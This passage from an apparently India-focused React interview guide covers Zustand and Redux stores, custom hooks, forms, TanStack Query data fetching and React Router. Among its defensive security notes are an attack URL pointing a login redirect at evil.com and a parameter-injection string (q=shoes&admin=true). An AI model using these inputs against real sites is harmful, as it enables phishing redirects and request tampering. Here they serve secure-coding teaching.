3. If you need "subscribe to a slice" behaviour (only re-render when `cart.count` changes), use a store with **selectors** (Zustand/Redux). Context can't do that natively.

## 8.4 Zustand: minimal global store with selectors

```jsx
import { create } from 'zustand';
import { persist } from 'zustand/middleware';

// A store is a hook. State + actions live together.
export const useCart = create(
  persist(
    (set, get) => ({
      items: [],
      add: (product) =>
        set((s) => {
          const found = s.items.find((i) => i.id === product.id);
          return {
            items: found
              ? s.items.map((i) => (i.id === product.id ? { ...i, qty: i.qty + 1 } : i))
              : [...s.items, { id: product.id, name: product.name, price: product.price, qty: 1 }],
          };
        }),
      remove: (id) => set((s) => ({ items: s.items.filter((i) => i.id !== id) })),
      total: () => get().items.reduce((sum, i) => sum + i.price * i.qty, 0),
    }),
    { name: 'cart-v1' }   // persisted to localStorage. Version the key so you can migrate later.
  )
);

// SELECTORS: this component re-renders ONLY when the count changes,
// not when a price or name changes.
function CartBadge() {
  const count = useCart((s) => s.items.reduce((n, i) => n + i.qty, 0));
  return <span className="badge">{count}</span>;
}

// Selecting several values? Returning a new object each time would always re-render.
// Use useShallow to compare the object's fields shallowly.
import { useShallow } from 'zustand/react/shallow';
const { add, remove } = useCart(useShallow((s) => ({ add: s.add, remove: s.remove })));
```

> **Security note:** never persist sensitive data (tokens, PII, payment details) in `localStorage` through a store's `persist` middleware. Any XSS can read it (Chapter 23). Persist only the cart's IDs/quantities, and **always re-price on the server** at checkout. Never trust a price that came from the client.

## 8.5 Redux Toolkit (RTK): when and how

Redux is still widely used in Indian enterprise and older product codebases, so you must know it. Modern Redux = **Redux Toolkit** (no hand-written action types, Immer built in).

```
   UI --dispatch(action)--> store --reducer(state, action)--> new state --> subscribed UI re-renders
                               ^
                         middleware (thunks, listeners, logging) sits here
```

```jsx
// features/cart/cartSlice.js
import { createSlice, createSelector } from '@reduxjs/toolkit';

const cartSlice = createSlice({
  name: 'cart',
  initialState: { items: {} },          // normalized: { [productId]: { id, qty } }
  reducers: {
    // Looks like mutation, but Immer turns it into an immutable update.
    added(state, action) {
      const { id } = action.payload;
      state.items[id] ??= { id, qty: 0 };
      state.items[id].qty += 1;
    },
    removed(state, action) { delete state.items[action.payload]; },
  },
});
export const { added, removed } = cartSlice.actions;
export default cartSlice.reducer;

// Memoized selector: recomputes only when items change, and returns the SAME array
// reference otherwise, so components using it don't re-render needlessly.
export const selectCartItems = createSelector(
  [(state) => state.cart.items],
  (items) => Object.values(items)
);

// store.js
import { configureStore } from '@reduxjs/toolkit';
export const store = configureStore({ reducer: { cart: cartSlice.reducer } });
// configureStore adds DevTools and dev-only checks: it warns if you mutate state
// or put non-serializable values (class instances, Promises) in the store.

// Component
import { useSelector, useDispatch } from 'react-redux';
function CartList() {
  const items = useSelector(selectCartItems);   // subscribe to a slice
  const dispatch = useDispatch();
  return items.map((i) => <Row key={i.id} item={i} onRemove={() => dispatch(removed(i.id))} />);
}
```

**Normalization:** store collections as `{ ids: [], entities: { id: item } }` (RTK's `createEntityAdapter` does this). Lookups become O(1), and updating one item doesn't create new references for the others.

**RTK Query** is Redux's built-in server-state tool (similar to TanStack Query). If a codebase already uses Redux, use RTK Query for fetching rather than thunks + manual loading flags.

## 8.6 Choosing: a comparison table

| | Context | Zustand | Redux Toolkit | Jotai |
|---|---|---|---|---|
| Boilerplate | Low | Very low | Medium | Very low |
| Selective subscriptions | No | Yes | Yes | Yes (atoms) |
| DevTools / time travel | No | Via middleware | Excellent | Some |
| Middleware ecosystem | No | Some | Large | Some |
| Best for | Theme, auth, locale, DI | Most apps' global state | Large teams, complex flows, strict conventions | Fine-grained, many independent pieces |

## 8.7 Interview follow-ups

**Q: Is Context a replacement for Redux?**
Context is a transport mechanism, not a store. It has no selectors, so all consumers re-render on any change. It's fine for low-frequency values; for frequently updated global state with many consumers, a store with selective subscriptions performs better and gives devtools/middleware.

**Q: Why shouldn't server data go in Redux?**
Server data is a *cache* of something you don't own. It needs staleness tracking, refetching, dedupe, invalidation after mutations, retry, pagination, and garbage collection. Hand-rolling that in Redux is boilerplate-heavy and buggy. TanStack Query / RTK Query exist for exactly this.

**Q: What is normalization and why do it?**
Storing entities by ID in a flat map instead of nested arrays. It avoids duplicates (the same user embedded in 20 posts), makes updates O(1) and localized, and keeps unrelated references stable, which helps memoization.

**Q: How do you prevent a Context consumer from re-rendering on unrelated changes?**
Split contexts by concern/frequency, separate state and dispatch, memoize the provider value, wrap expensive consumers' children in `memo`, or switch to a selector-based store.

---


# Chapter 9: Custom Hooks & the Rules of Hooks

## 9.1 The Rules, and *why* they exist

1. **Only call hooks at the top level**: not inside conditions, loops, nested functions, or after an early `return`.
2. **Only call hooks from React function components or custom hooks** (names starting with `use`).

**Why:** React doesn't know hook names. It identifies each hook by **call order**. Internally a fiber stores hooks as a linked list:

```
 Render 1:  useState('Asha') -> slot 0
            useState(25)     -> slot 1
            useEffect(...)   -> slot 2

 If on render 2 a condition skips the first useState:
            useState(25)     -> reads slot 0  -> gets 'Asha'!   (wrong state)
            useEffect(...)   -> reads slot 1  -> crash or nonsense
```

```jsx
// BAD
function Profile({ userId }) {
  if (!userId) return null;          // early return BEFORE a hook
  const [tab, setTab] = useState('posts');  // hook count differs between renders -> error
}

// GOOD: hooks first, conditions after
function Profile2({ userId }) {
  const [tab, setTab] = useState('posts');
  if (!userId) return null;
}
```

Exception: React 19's `use()` **can** be called conditionally (it reads a promise or context; it isn't a stateful slot in the same way).

## 9.2 Custom hooks share *logic*, not *state*

A custom hook is a function that calls other hooks. **Each component that calls it gets its own independent state.**

```jsx
// Two components using useToggle() do NOT share `on`. Each has its own.
function useToggle(initial = false) {
  const [on, setOn] = useState(initial);
  // useCallback so consumers can pass `toggle` to memoized children safely
  const toggle = useCallback(() => setOn((v) => !v), []);
  return [on, toggle];
}
```

To *share* state, combine a hook with Context or a store.

## 9.3 Production-quality custom hooks you should be able to write

### `useDebouncedValue`

```jsx
export function useDebouncedValue(value, delay = 300) {
  const [debounced, setDebounced] = useState(value);
  useEffect(() => {
    const id = setTimeout(() => setDebounced(value), delay);   // schedule the update
    return () => clearTimeout(id);   // value changed before delay passed? cancel the old timer
  }, [value, delay]);
  return debounced;
}

// Usage: the input stays instant; the API is only called 300ms after the user stops typing.
const [q, setQ] = useState('');
const debouncedQ = useDebouncedValue(q, 300);
const { data } = useQuery({ queryKey: ['search', debouncedQ], queryFn: () => search(debouncedQ), enabled: debouncedQ.length > 1 });
```

### `useLocalStorage` (SSR-safe, cross-tab synced, with error handling)

```jsx
export function useLocalStorage(key, initialValue) {
  const read = useCallback(() => {
    if (typeof window === 'undefined') return initialValue;   // SSR: no window
    try {
      const raw = window.localStorage.getItem(key);
      return raw !== null ? JSON.parse(raw) : initialValue;
    } catch {
      return initialValue;   // corrupted JSON or storage blocked (Safari private mode)
    }
  }, [key]);  // eslint-disable-line -- initialValue treated as initial only

  const [value, setValue] = useState(read);

  const set = useCallback((next) => {
    setValue((prev) => {
      const v = typeof next === 'function' ? next(prev) : next;
      try { window.localStorage.setItem(key, JSON.stringify(v)); } catch { /* quota exceeded */ }
      return v;
    });
  }, [key]);

  useEffect(() => {
    // The 'storage' event fires in OTHER tabs when this key changes: keep tabs in sync.
    const onStorage = (e) => { if (e.key === key) setValue(read()); };
    window.addEventListener('storage', onStorage);
    return () => window.removeEventListener('storage', onStorage);
  }, [key, read]);

  return [value, set];
}
// Hydration note (Next.js): the server renders initialValue, the client may read something
// else -> mismatch. Read storage in an effect after mount, or use useSyncExternalStore with
// a server snapshot (Ch 18).
```

### `useFetch` (interview version, with abort, status and refetch)

```jsx
export function useFetch(url, options) {
  const [state, setState] = useState({ status: 'idle', data: null, error: null });
  const [nonce, setNonce] = useState(0);              // bump to refetch

  useEffect(() => {
    if (!url) return;
    const controller = new AbortController();
    setState((s) => ({ ...s, status: 'loading' }));   // keep old data while reloading
    fetch(url, { ...options, signal: controller.signal })
      .then(async (res) => {
        if (!res.ok) throw Object.assign(new Error(`HTTP ${res.status}`), { status: res.status });
        return res.json();
      })
      .then((data) => setState({ status: 'success', data, error: null }))
      .catch((error) => {
        if (error.name !== 'AbortError') setState((s) => ({ ...s, status: 'error', error }));
      });
    return () => controller.abort();
  }, [url, nonce]);  // options deliberately excluded: callers should pass a stable/primitive url

  const refetch = useCallback(() => setNonce((n) => n + 1), []);
  return { ...state, refetch };
}
```

Then say: *"In production I'd use TanStack Query, because this has no caching, dedupe, retries, or background refetch."*

### `useIntersectionObserver` (for infinite scroll and lazy loading)

```jsx
export function useInView({ rootMargin = '200px', threshold = 0 } = {}) {
  const [inView, setInView] = useState(false);
  const [node, setNode] = useState(null);   // callback ref stored in state -> effect re-runs on new node

  useEffect(() => {
    if (!node) return;
    const io = new IntersectionObserver(([entry]) => setInView(entry.isIntersecting), { rootMargin, threshold });
    io.observe(node);
    return () => io.disconnect();
  }, [node, rootMargin, threshold]);

  return [setNode, inView];   // usage: const [ref, inView] = useInView(); <div ref={ref} />
}
```

### Others to know: `useMediaQuery` (via `useSyncExternalStore` + `matchMedia`), `useClickOutside`, `useEventListener`, `useInterval` (Dan Abramov's version using a latest-callback ref), `usePrevious`, `useOnlineStatus`, `useCopyToClipboard`.

```jsx
export function useClickOutside(ref, handler) {
  useEffect(() => {
    function onPointerDown(e) {
      // ignore clicks inside the element (e.g. inside the dropdown)
      if (!ref.current || ref.current.contains(e.target)) return;
      handler(e);
    }
    // pointerdown (not click) so it fires before focus moves; covers mouse + touch + pen
    document.addEventListener('pointerdown', onPointerDown);
    return () => document.removeEventListener('pointerdown', onPointerDown);
  }, [ref, handler]);   // tip: callers should pass a stable handler (useCallback)
}
```

## 9.4 Testing custom hooks

```jsx
import { renderHook, act } from '@testing-library/react';
test('useToggle flips', () => {
  const { result } = renderHook(() => useToggle());
  expect(result.current[0]).toBe(false);
  act(() => result.current[1]());          // act() flushes the state update
  expect(result.current[0]).toBe(true);
});
```

## 9.5 Interview follow-ups

**Q: Why can't hooks be called conditionally?**
React stores hook state in an ordered list per component and matches calls by position. Changing the number or order of calls between renders misaligns state.

**Q: Do two components using the same custom hook share state?**
No. Each call creates its own state slots. Custom hooks reuse stateful *logic*.

**Q: Why must custom hooks start with `use`?**
So the linter (and React Compiler) can recognize them and enforce the rules of hooks inside them and for their callers.

---

# Chapter 10: Forms

## 10.1 Controlled vs uncontrolled

| | Controlled | Uncontrolled |
|---|---|---|
| Source of truth | React state (`value` + `onChange`) | The DOM (`defaultValue`, read via ref or `FormData`) |
| Re-render per keystroke | Yes (the component holding the state) | No |
| Instant validation / formatting | Easy | Harder |
| Example | `<input value={v} onChange={e => setV(e.target.value)} />` | `<input name="email" defaultValue="" />` |

**The bug interviewers plant:** `<input value={value} />` without `onChange` → read-only input (React warns). And `value={undefined}` then later a string → "changing an uncontrolled input to be controlled" warning. Always initialize to `''`, not `undefined`.

Big forms with every field controlled at the top re-render the whole form on each keystroke. That's why form libraries (React Hook Form) use **uncontrolled inputs + refs** internally and subscribe to only what's needed.

## 10.2 React Hook Form + Zod: the industry standard

```jsx
import { useForm } from 'react-hook-form';
import { zodResolver } from '@hookform/resolvers/zod';
import { z } from 'zod';

// One schema = validation rules + TypeScript types. SHARE it with the backend if you can
// (monorepo package) so client and server validate identically.
const signupSchema = z.object({
  name: z.string().trim().min(2, 'Name is too short').max(60),
  email: z.string().trim().toLowerCase().email('Enter a valid email'),
  phone: z.string().regex(/^[6-9]\d{9}$/, 'Enter a 10-digit Indian mobile number'),
  password: z.string().min(10, 'Use at least 10 characters'),
  confirm: z.string(),
}).refine((d) => d.password === d.confirm, { path: ['confirm'], message: 'Passwords do not match' });

export function SignupForm() {
  const {
    register, handleSubmit, setError,
    formState: { errors, isSubmitting },
  } = useForm({ resolver: zodResolver(signupSchema), mode: 'onBlur' });   // validate on blur, not every key

  async function onSubmit(values) {
    const res = await fetch('/api/signup', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(values),
    });
    if (res.status === 409) {
      // Map a server error back onto the field. The SERVER is the real validator.
      setError('email', { message: 'An account with this email already exists' });
      return;
    }
    if (!res.ok) { setError('root', { message: 'Something went wrong. Try again.' }); return; }
    // success: navigate / toast
  }

  return (
    <form onSubmit={handleSubmit(onSubmit)} noValidate>
      <label htmlFor="email">Email</label>
      <input
        id="email" type="email" autoComplete="email"
        {...register('email')}                           // wires name, ref, onChange, onBlur
        aria-invalid={!!errors.email}                    // a11y: announce invalid state
        aria-describedby={errors.email ? 'email-err' : undefined}
      />
      {errors.email && <p id="email-err" role="alert">{errors.email.message}</p>}

      {/* ...other fields the same way... */}

      {errors.root && <p role="alert">{errors.root.message}</p>}
      {/* Disable while submitting to prevent double submits (the server should ALSO be
          idempotent: see Idempotency Keys in the backend guide) */}
      <button disabled={isSubmitting}>{isSubmitting ? 'Creating…' : 'Create account'}</button>
    </form>
  );
}
```

> **Security rule #1 of forms:** client-side validation is **UX, not security**. Anyone can skip your React app and call the API with curl. The server must validate everything again (Zod on the server, too).

## 10.3 React 19 Actions: forms without the boilerplate

React 19 lets `<form action={fn}>` take a **function**. React handles pending state, errors, and (with Next.js Server Actions) can even submit **before JavaScript loads** (progressive enhancement).

```jsx
'use client';
import { useActionState } from 'react';
import { useFormStatus } from 'react-dom';

// The action receives the previous state and the FormData.
async function subscribe(prevState, formData) {
  const email = String(formData.get('email') ?? '').trim();
  if (!/^\S+@\S+\.\S+$/.test(email)) return { ok: false, error: 'Invalid email' };
  const res = await fetch('/api/newsletter', { method: 'POST', body: JSON.stringify({ email }) });
  if (!res.ok) return { ok: false, error: 'Could not subscribe. Try again.' };
  return { ok: true, error: null };
}

function SubmitButton() {
  // Reads the status of the PARENT <form>. Must be rendered inside that form.
  const { pending } = useFormStatus();
  return <button disabled={pending}>{pending ? 'Subscribing…' : 'Subscribe'}</button>;
}

export function Newsletter() {
  // [state returned by last action, the wrapped action to pass to the form, isPending]
  const [state, formAction, isPending] = useActionState(subscribe, { ok: false, error: null });
  return (
    <form action={formAction}>
      <input name="email" type="email" required />
      <SubmitButton />
      {state.error && <p role="alert">{state.error}</p>}
      {state.ok && <p>Subscribed!</p>}
    </form>
  );
  // Note: after a successful action, React 19 resets uncontrolled form fields automatically.
}
```

### `useOptimistic`: instant UI, then reconcile

```jsx
'use client';
import { useOptimistic, startTransition } from 'react';

function LikeButton({ postId, liked, count, toggleLike /* a Server Action or API call */ }) {
  // optimistic state = real state + pending optimistic changes. When the action finishes,
  // React drops the optimistic value and shows the real (server-confirmed) state.
  const [optimistic, setOptimistic] = useOptimistic(
    { liked, count },
    (current, nextLiked) => ({ liked: nextLiked, count: current.count + (nextLiked ? 1 : -1) })
  );

  function onClick() {
    startTransition(async () => {
      setOptimistic(!optimistic.liked);   // UI updates instantly
      await toggleLike(postId);           // if this throws, the optimistic state is discarded (rollback)
    });
  }
  return <button aria-pressed={optimistic.liked} onClick={onClick}>♥ {optimistic.count}</button>;
}
```

## 10.4 Real-world form concerns

- **Double submit**: disable the button while pending, *and* send an idempotency key to the server for payments/orders.
- **Unsaved changes**: warn on navigation (`beforeunload` for tab close, router blockers for in-app navigation).
- **Autosave drafts**: debounce + save to the server or `localStorage` (non-sensitive only).
- **Accessibility**: every input has a `<label>`, errors use `aria-describedby` + `role="alert"`, focus the first invalid field on submit (RHF does this with `shouldFocusError`).
- **Autocomplete attributes** (`autoComplete="email"`, `"one-time-code"`, `"new-password"`) make mobile forms dramatically faster, and password managers work.
- **Indian specifics**: phone validation (`/^[6-9]\d{9}$/`), PIN codes (6 digits), PAN format, GSTIN, ₹ formatting with `Intl.NumberFormat('en-IN', { style: 'currency', currency: 'INR' })` (gives lakh/crore grouping: ₹1,00,000).

## 10.5 Interview follow-ups

**Q: Controlled vs uncontrolled: which and when?**
Controlled when you need instant validation, formatting, conditional fields, or the value drives other UI. Uncontrolled (or a library like RHF) for large forms and performance, or when you just read values on submit. Files (`<input type="file">`) are always uncontrolled.

**Q: How do you prevent double submission?**
Disable the button during submit (UI), guard against concurrent submits in the handler, and make the backend idempotent (an idempotency key per form instance) because the UI can't stop retries from the network layer or a user with two tabs.

**Q: What does `useFormStatus` need to work?**
It must be called in a component rendered *inside* the `<form>` whose status it reads.

**Q: What's `useOptimistic` and what happens on failure?**
It shows a temporary optimistic state while an async action (transition) is pending. When the action completes or throws, React discards the optimistic value and renders the real state, which effectively rolls back; you should also surface an error.

---

# Chapter 11: Data Fetching, the Real Way

## 11.1 The real-world problem

The "`useEffect` + `useState` + `fetch`" pattern works in a demo and fails in production:

- No caching: navigate away and back → a spinner again, a duplicate request.
- Two components need the same data → two identical requests.
- Race conditions (Chapter 6).
- Stale data: the user edits a product, but the list still shows the old name.
- No retry on flaky mobile networks; no refetch when the tab regains focus.
- Waterfalls: the parent fetches, then renders the child, which fetches, which renders a grandchild that fetches...

## 11.2 Server state is a cache

The mental shift: data from the server isn't "your state", it's a **cache of the server's state** at a point in time. Caches need: keys, freshness rules, invalidation, deduplication, background refresh, and garbage collection. That's exactly what **TanStack Query** (React Query) provides.

### Stale-while-revalidate (SWR)

```
 1st visit:   [loading...] ----fetch----> show data   (cache: fresh for staleTime)
 2nd visit:   show CACHED data instantly ---> (if stale) refetch in background ---> swap in new data
              no spinner! the user sees something useful immediately
```

## 11.3 TanStack Query: core usage

```jsx
// main.jsx
import { QueryClient, QueryClientProvider } from '@tanstack/react-query';

const queryClient = new QueryClient({
  defaultOptions: {
    queries: {
      staleTime: 30_000,        // data is "fresh" for 30s: no refetch on mount/focus during that time
      gcTime: 5 * 60_000,       // unused cache entries garbage-collected after 5 min
      retry: (count, err) => err.status >= 500 && count < 2,   // don't retry 4xx (they won't fix themselves)
      refetchOnWindowFocus: true,   // great for dashboards: the tab regains focus -> fresh data
    },
  },
});
// <QueryClientProvider client={queryClient}><App/></QueryClientProvider>
```

```jsx
// api/products.js: keep fetchers + key factories together. Consistent keys are EVERYTHING.
export const productKeys = {
  all: ['products'],
  lists: () => [...productKeys.all, 'list'],
  list: (filters) => [...productKeys.lists(), filters],        // ['products','list',{category,page}]
  detail: (id) => [...productKeys.all, 'detail', id],
};

export async function fetchProducts({ category, page }, signal) {
  const params = new URLSearchParams({ category, page: String(page) });
  const res = await fetch(`/api/products?${params}`, { signal });   // signal: TanStack aborts stale requests
  if (!res.ok) throw Object.assign(new Error('Failed to load products'), { status: res.status });
  return res.json();
}

// ProductList.jsx
import { useQuery, keepPreviousData } from '@tanstack/react-query';

function ProductList({ category, page }) {
  const { data, isPending, isError, error, isFetching, isPlaceholderData } = useQuery({
    queryKey: productKeys.list({ category, page }),   // the key INCLUDES all inputs -> no races
    queryFn: ({ signal }) => fetchProducts({ category, page }, signal),
    placeholderData: keepPreviousData,                // keep page 1 visible while page 2 loads
  });

  if (isPending) return <Skeleton />;                 // no data yet at all
  if (isError) return <ErrorState error={error} />;
  return (
    <>
      {isFetching && <TopProgressBar />}              {/* background refresh indicator */}
      <Grid items={data.items} dimmed={isPlaceholderData} />
    </>
  );
}
```

**Why there's no race condition here:** each `queryKey` is a separate cache entry. When `page` changes, the component reads a different key; a late response for the old key just fills the old entry.

**Deduplication:** ten components calling `useQuery` with the same key → one network request.

## 11.4 Mutations and cache invalidation

```jsx
import { useMutation, useQueryClient } from '@tanstack/react-query';

function useUpdateProduct() {
  const qc = useQueryClient();
  return useMutation({
    mutationFn: (p) => fetch(`/api/products/${p.id}`, {
      method: 'PATCH', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(p),
    }).then((r) => { if (!r.ok) throw new Error('Update failed'); return r.json(); }),

    onSuccess: (updated) => {
      // Option A: put the server's response straight into the detail cache (no refetch)
      qc.setQueryData(productKeys.detail(updated.id), updated);
      // Option B: mark ALL product lists stale -> active ones refetch now, others on next use.
      // Prefix matching: ['products','list'] invalidates every list regardless of filters.
      qc.invalidateQueries({ queryKey: productKeys.lists() });
    },
  });
}
```

### Optimistic update with rollback (asked in senior interviews)

```jsx
function useToggleTodo() {
  const qc = useQueryClient();
  const key = ['todos'];
  return useMutation({
    mutationFn: (todo) => api.patch(`/todos/${todo.id}`, { done: !todo.done }),

    onMutate: async (todo) => {
      await qc.cancelQueries({ queryKey: key });      // 1. stop in-flight refetches from overwriting us
      const previous = qc.getQueryData(key);          // 2. snapshot for rollback
      qc.setQueryData(key, (old = []) =>              // 3. optimistically update the cache
        old.map((t) => (t.id === todo.id ? { ...t, done: !t.done } : t)));
      return { previous };                            // -> becomes `context` below
    },
    onError: (_err, _todo, context) => {
      qc.setQueryData(key, context.previous);         // 4. roll back on failure
      toast.error('Could not update. Reverted.');
    },
    onSettled: () => qc.invalidateQueries({ queryKey: key }),  // 5. sync with the server's truth either way
  });
}
```

**When NOT to be optimistic:** payments, stock reservation, anything where showing success that later fails is harmful. Show a pending state instead.

## 11.5 Infinite scroll with cursor pagination

```jsx
import { useInfiniteQuery } from '@tanstack/react-query';

function Feed() {
  const { data, fetchNextPage, hasNextPage, isFetchingNextPage, status } = useInfiniteQuery({
    queryKey: ['feed'],
    queryFn: ({ pageParam, signal }) =>
      fetch(`/api/feed?cursor=${pageParam ?? ''}&limit=20`, { signal }).then((r) => r.json()),
    initialPageParam: null,
    // The backend returns { items, nextCursor }. Cursor pagination doesn't skip or duplicate
    // items when new posts are inserted (unlike offset pagination; see the backend guide).
    getNextPageParam: (lastPage) => lastPage.nextCursor ?? undefined,  // undefined = no more pages
  });

  const [sentinelRef, inView] = useInView({ rootMargin: '400px' });   // Ch 9 hook
  useEffect(() => {
    if (inView && hasNextPage && !isFetchingNextPage) fetchNextPage();
  }, [inView, hasNextPage, isFetchingNextPage, fetchNextPage]);

  if (status === 'pending') return <FeedSkeleton />;
  return (
    <>
      {data.pages.flatMap((p) => p.items).map((post) => <PostCard key={post.id} post={post} />)}
      <div ref={sentinelRef} aria-hidden />
      {isFetchingNextPage && <Spinner />}
      {!hasNextPage && <p>You're all caught up</p>}
    </>
  );
}
// For thousands of items, combine with virtualization (Ch 14) or the DOM grows forever.
```

## 11.6 Avoiding waterfalls

```
 WATERFALL (sequential):                 PARALLEL:
 Page fetch user   ████                  user   ████
   Child fetch orders   ████             orders ████
     Grandchild fetch items  ████        items  ████
 total = 3 round trips                   total = 1 round trip
```

Fixes:

- **Hoist fetches**: start all independent queries at the route level (React Router loaders, Next.js Server Components, or `useQueries`).
- **Prefetch** on hover/intent: `queryClient.prefetchQuery(...)` in `onMouseEnter` of a link.
- If B depends on A (needs A's ID), it's a genuine dependency. Consider a backend endpoint that returns both (a BFF), or `enabled: !!a` for dependent queries.

## 11.7 Suspense for data and `use()`

```jsx
// With Suspense, components "suspend" while data loads; the nearest <Suspense> shows a fallback.
import { useSuspenseQuery } from '@tanstack/react-query';

function UserProfile({ id }) {
  const { data } = useSuspenseQuery({ queryKey: ['user', id], queryFn: () => getUser(id) });
  return <h1>{data.name}</h1>;   // `data` is always defined here: no loading branches
}

<ErrorBoundary fallback={<ErrorState />}>
  <Suspense fallback={<ProfileSkeleton />}>
    <UserProfile id={id} />
  </Suspense>
</ErrorBoundary>
```

React 19's `use(promise)` reads a promise inside render and suspends until it resolves. The key rule: **the promise must be created outside the render** (cached, or passed from a Server Component / loader). Creating a new promise in render on every render → infinite suspend loop.

```jsx
// Server Component starts the fetch WITHOUT awaiting, and passes the promise down:
export default function Page() {
  const commentsPromise = getComments();    // starts now, in parallel with rendering
  return (
    <Suspense fallback={<p>Loading comments…</p>}>
      <Comments commentsPromise={commentsPromise} />
    </Suspense>
  );
}
// Client Component
'use client';
import { use } from 'react';
function Comments({ commentsPromise }) {
  const comments = use(commentsPromise);   // suspends until resolved; errors go to the error boundary
  return comments.map((c) => <p key={c.id}>{c.text}</p>);
}
```

## 11.8 Security angle

- **Never put secrets in client fetches** (API keys for paid third-party APIs). Anything in the bundle is public. Proxy through your backend/BFF.
- Use `encodeURIComponent` / `URLSearchParams` when building URLs from user input (prevents parameter injection like `q=shoes&admin=true`).
- `credentials: 'include'` sends cookies cross-origin; the server's CORS must be strict about allowed origins (backend guide, Ch 33).
- Clear the query cache on **logout** (`queryClient.clear()`), or the next user on a shared computer can see the previous user's cached data.
- Don't trust IDs in responses for authorization decisions on the client; the server enforces access (IDOR).

## 11.9 Interview follow-ups

**Q: Why use TanStack Query instead of useEffect + fetch?**
It treats server data as a cache: keyed caching, deduplication, stale-while-revalidate, background refetch on focus/reconnect, retries with backoff, pagination/infinite helpers, mutation + invalidation, optimistic updates, request cancellation, and garbage collection. Hand-rolled versions get all of these subtly wrong.

**Q: `staleTime` vs `gcTime`?**
`staleTime`: how long data is considered fresh (no automatic refetch). `gcTime`: how long an *unused* (no observers) cache entry is kept in memory before being deleted. Default staleTime is 0 (always stale → refetch on mount/focus); default gcTime is 5 minutes.

**Q: After a mutation, how do you update the UI?**
Invalidate related queries (refetch), or update the cache directly with `setQueryData` using the response, or do an optimistic update with rollback. Choose based on how costly a refetch is and how bad a temporary wrong state would be.

**Q: What is a request waterfall and how do you fix it?**
Sequential requests caused by fetching inside nested components that only render after their parent's data arrives. Fix by hoisting/parallelizing fetches to the route level, prefetching, using loaders/Server Components, or combining endpoints.

---

# Chapter 12: Routing

## 12.1 How SPA routing works

In a classic website, each link → a full HTTP request → a new HTML page. In an SPA, the router **intercepts link clicks**, calls `history.pushState()` to change the URL without reloading, and renders the matching component. The Back button fires `popstate`, which the router listens to.

```
 <Link to="/orders/42"> click
    -> e.preventDefault()  (no full reload)
    -> history.pushState({}, '', '/orders/42')
    -> router matches '/orders/:id' -> renders <OrderPage id="42">
 Back button -> 'popstate' event -> router re-matches the previous URL
```

**Deployment gotcha:** refreshing `/orders/42` asks the **server** for that path. A static host returns 404 unless you configure a fallback to `index.html` (SPA fallback / rewrite rule). Classic fresher bug on Netlify/Vercel/S3 deployments.

## 12.2 React Router (v6.4+/v7) with nested routes and loaders

```jsx
import { createBrowserRouter, RouterProvider, Outlet, redirect } from 'react-router';

const router = createBrowserRouter([
  {
    path: '/',
    element: <RootLayout />,          // header/footer stay mounted across child routes
    errorElement: <RouteError />,     // catches render + loader errors under this route
    children: [
      { index: true, element: <Home /> },
      {
        path: 'orders',
        element: <RequireAuth><Outlet /></RequireAuth>,
        children: [
          {
            index: true,
            // Loader runs BEFORE the route renders, and in parallel for nested routes:
            // no fetch-on-render waterfalls.
            loader: ({ request }) => fetchOrders(new URL(request.url).searchParams, request.signal),
            element: <OrdersPage />,
          },
          {
            path: ':orderId',
            loader: ({ params, request }) => fetchOrder(params.orderId, request.signal),
            // Code splitting: this route's component is downloaded only when visited
            lazy: () => import('./routes/OrderDetail'),
          },
        ],
      },
      { path: 'login', element: <Login /> },
      { path: '*', element: <NotFound /> },
    ],
  },
]);

export default function App() { return <RouterProvider router={router} />; }
```

## 12.3 Protected routes

```jsx
import { Navigate, useLocation } from 'react-router';

function RequireAuth({ children }) {
  const { user, status } = useAuth();      // e.g. from GET /api/me on app start
  const location = useLocation();
  if (status === 'loading') return <FullPageSpinner />;   // don't flash the login page
  if (!user) {
    // Remember where they were going, so we can send them back after login
    return <Navigate to="/login" replace state={{ from: location.pathname + location.search }} />;
  }
  return children;
}

// After login:
const from = location.state?.from;
// SECURITY: only redirect to SAME-SITE relative paths. An attacker could otherwise craft
// /login?next=https://evil.com and use your login page as an open redirect (Ch 23).
const safe = typeof from === 'string' && from.startsWith('/') && !from.startsWith('//') ? from : '/';
navigate(safe, { replace: true });
```

> **Critical concept:** a protected route only hides **UI**. It is *not* security. The JS bundle containing the admin page is downloadable by anyone, and every API call must be authorized **on the server**. Frontend route guards are UX.

Role-based UI (`{user.role === 'admin' && <DeleteButton/>}`) is the same: convenience, not protection.

## 12.4 URL as state

Filters, sort, pagination and tabs belong in the URL: shareable, bookmarkable, survive refresh, and the Back button works.

```jsx
import { useSearchParams } from 'react-router';

function ProductFilters() {
  const [params, setParams] = useSearchParams();
  const category = params.get('category') ?? 'all';
  const page = Math.max(1, Number(params.get('page')) || 1);   // parse + validate: URLs are user input

  function setCategory(c) {
    setParams((prev) => {
      const next = new URLSearchParams(prev);
      next.set('category', c);
      next.delete('page');          // reset pagination when the filter changes
      return next;
    });
  }
  // ... and useQuery({ queryKey: ['products', { category, page }] }) reads the same values
}
```

Use `replace: true` for high-frequency changes (typing in a search box) so you don't fill the history with one entry per keystroke.

## 12.5 Scroll restoration, focus and a11y on navigation

- SPAs don't reset scroll on navigation by default. React Router has `<ScrollRestoration />`.
- Screen readers don't announce SPA page changes. Move focus to the new page's `<h1>` or use a live region announcing the title. Update `document.title` per route.

## 12.6 Interview follow-ups

**Q: How does client-side routing work without reloading?**
The History API (`pushState`/`replaceState` + the `popstate` event). The router intercepts link clicks, updates the URL, and renders matching components.

**Q: Why does my deployed SPA 404 on refresh?**
The server has no file at `/orders/42`. Configure the host to rewrite unknown paths to `index.html`, while still returning real 404s for missing assets.

**Q: Are protected routes secure?**
No. They control what UI is shown. All data and actions must be authorized by the server; the client bundle and API are fully visible to an attacker.

**Q: Why put filters in the URL instead of state?**
Shareable links, refresh-safe, Back/Forward works, deep-linkable from emails/ads, and the URL becomes the single source of truth that data queries key off.

---


# Part C: Performance

# Chapter 13: Rendering Performance

## 13.1 The real-world problem

An admin table with 500 rows and a search box: typing a letter freezes the page for 300 ms. The fresher wraps everything in `useMemo` and `useCallback` and nothing improves. The senior opens the **React Profiler**, sees that every keystroke re-renders all 500 rows because the search state lives in the page component, moves the state down (or defers the filtering), and fixes it in 10 minutes. **Measure first, then fix the cause.**

## 13.2 The golden rules (in order)

1. **Measure** (Profiler, Performance panel). Don't guess.
2. **Fix the structure** before reaching for memo: colocate state, move content up/pass children, split components, avoid creating components in render.
3. **Make the expensive thing cheaper** (virtualize big lists, debounce, defer).
